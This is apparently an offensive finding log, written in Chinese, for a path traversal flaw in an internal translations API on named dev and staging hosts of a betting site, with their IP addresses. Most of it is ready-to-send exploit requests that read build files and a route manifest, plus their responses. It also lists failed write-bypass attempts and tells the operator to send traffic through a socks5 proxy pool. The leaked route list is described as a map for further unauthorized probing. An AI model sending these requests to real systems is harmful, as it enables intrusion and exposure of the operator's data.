# dev/staging.esportsbet.io /api/internal/translations 未鉴权路径穿越（任意 .json 读取）
# category: path-traversal | severity: medium | verified: 2026-11-04 (finding_id=131)
# 应用: djesports v0.0.1 / Next.js 13.5.11；dev/staging 为独立部署实例（直连 origin，无 CDN）

## 关联条目（职责划分，勿重复手搓）
- esportsbet-translations-path-traversal（id 591）：生产域 esportsbet.io 同接口读原语（high，CloudFront 前置）
- esportsbet-translations-write-gated-negative（id 594）：生产域写门禁证否；
  其描述留有待验证项「dev/staging(NODE_ENV=development) 上写能力待测」——本条已实测闭环：
  dev/staging 同样 403，写原语在全部已知实例均不成立。

## 资产
- dev.esportsbet.io     18.157.162.113
- staging.esportsbet.io 54.93.150.147
两实例与生产 esportsbet.io 为不同部署，接口行为同构，复现仅需换 Host。

## 前置条件
- 无需账号/Cookie/凭据，接口零鉴权
- 本环境访问外网目标需经 proxy_pool socks5 出口（任一可用节点）；
  curl 必须 --socks5-hostname（让代理侧解析 DNS，避开本机 fake-ip 污染）

## 复现请求与判据

### 1) 穿越 4 层读构建根 package.json —— 证穿越 + 拿技术栈
GET /api/internal/translations/?lang=en-us&file=../../../../package.json HTTP/1.1
Host: dev.esportsbet.io

→ 判据：HTTP/2 200 {"name":"djesports","version":"0.0.1","dependencies":{"next":"13.5.11",...}}
   staging 同请求同回显（200 + 同一 package.json）。

### 2) 读路由清单 —— 拿攻击面地图
GET /api/internal/translations/?lang=en-us&file=../../../../.next/server/pages-manifest.json HTTP/1.1
Host: staging.esportsbet.io

→ 判据：HTTP/2 200 (7728B)，共 127 条路由（含 /translation-manager、/wallet 等），
   可逐条拿去做未授权探测。

### 3) 读构建配置
GET /api/internal/translations/?lang=en-us&file=../../../../.next/required-server-files.json HTTP/1.1

→ 判据：HTTP/2 200 (12047B)；dev/staging 泄露 distDir=../../dist/apps/djesports/.next、env={}
   （生产实例泄露的是 appDir=/app/apps/djesports 绝对路径——两部署形态泄露内容不同）。

### 4) 写路线探针（必测，预期失败）
PUT /api/internal/translations/?lang=en-us&file=i3377-probe.json HTTP/1.1
Host: dev.esportsbet.io
Content-Type: application/json

{"i3377":"probe"}

→ 判据：HTTP/2 403 {"error":"Only available in development"}
   随后 GET 同一 file → 404 File not found，确认未落盘。
   DELETE /api/internal/translations/?lang=en-us&file=i3377-probe.json&key=i3377 → 同样 403。

## 已证否路线（勿再走）
名义 development 的 dev 实例，写门禁仍按 NODE_ENV 拦截。以下绕过全部失败：
- Host 伪造 / X-Forwarded-Host 伪造
- ?dev=true
- POST + X-HTTP-Method-Override: PUT（方法覆盖）
结论：写原语在 dev/staging 不成立，实际危害=未授权信息泄露（GET 仅限 .json 后缀）。

## 失败时常见原因
- ../ 层数不匹配部署深度：本环境 4 层恰好到构建根，其他部署 2~8 层逐级试
- 目标非 .json 必 404（接口限定 .json 后缀，BUILD_ID/无后缀文件读不到）
- 本机 DNS fake-ip 污染：必须用 --socks5-hostname 而不是 --socks5